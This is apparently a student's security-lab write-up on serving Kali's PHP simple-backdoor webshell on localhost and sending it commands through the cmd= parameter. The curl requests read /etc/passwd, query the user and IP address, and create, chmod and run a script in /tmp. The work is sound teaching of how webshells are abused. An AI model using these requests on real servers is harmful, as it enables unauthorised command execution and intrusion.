# Introduction

When we were exploiting Pippin we made a webshell to get access to parts of the system we're not supposed to. It should be the php script you should have made or just the one in Week 7.1 that I made. 

For this section, rather then exploit Pippin we are going to be using our local Kali machine. 

# Initial setup
I made a new directory in my Week07 code directory called webshell. In there I copied a premade webshell that comes with Kali to that new directory. This php script can be found at:

- `/usr/share/webshells/php/simple-backdoor.php`

Once its copied over we can start a basic server with:

- `php -S 127.0.0.1:8090 -t .`
  -`-S 127.0.0.1:8090` starts a built-in PHP development server, listening on`127.0.0.1` at port `8090`
  - `-t .` sets the document root to `.` (the current directory)

The reason we set the port so high is because using a high port (>1024) means you don't need to be root. 

# Started Server

Once you start the server open a new terminal so we can run commands.

An easy way to check if our webshell is actually working is by catting for `/etc/passwd`

- `curl "http://127.0.0.1:8090/simple-backdoor.php?cmd=cat+/etc/passwd"`

>[!NOTE]
>An important thing to note is that all spaces in the `cmd=` field need to be a `+` since the space character isn't interpreted. You could also use the URL encode character of `%20` which is also just the space character. 

If you get your /etc/passwd file as a return then you know your shell is not secure and exploitable. 

# Other commands for this Lab
Since we know the basic syntax for this lab now with the first command, all thats left is to do a couple of other things.

We want: 
●   IP Address Information
●   Current User
●   Use the webshell to create script.sh with an arbitrary command.
●   Change script.sh to executable
●   Run your script.sh

To execute on all these demands we can use the following commands:

Ip address:
```bash
curl "http://127.0.0.1:8090/simple-backdoor.php?cmd=ip+addr"
```

Current User
```bash
curl "http://127.0.0.1:8090/simple-backdoor.php?cmd=whoami"
```

Creating a script with echo
```bash 
curl "http://127.0.0.1:8090/simple-backdoor.php?cmd=echo+'#!/bin/bash'+>+/tmp/script.sh"
curl "http://127.0.0.1:8090/simple-backdoor.php?cmd=echo+'whoami'+>>+/tmp/script.sh"
```

Making the script executable
```bash
curl "http://127.0.0.1:8090/simple-backdoor.php?cmd=chmod+%2Bx+/tmp/script.sh"
```
Since space is also the `+` sign we need to encode `+` with URL encoding. Hence `%2B` = `+`

Running the Script
```bash 
curl "http://127.0.0.1:8090/simple-backdoor.php?cmd=/tmp/script.sh"
```

## Key concepts for this
- The URL bar shows the cmd= parameter — this is exactly how attackers exploit vulnerable web apps
- Spaces become + in URL encoding
- Special characters like >, >>, | need URL encoding (%3E, %3E%3E, %7C)
- Listening on 127.0.0.1 (loopback only) vs 0.0.0.0 (all interfaces) is an important security distinction



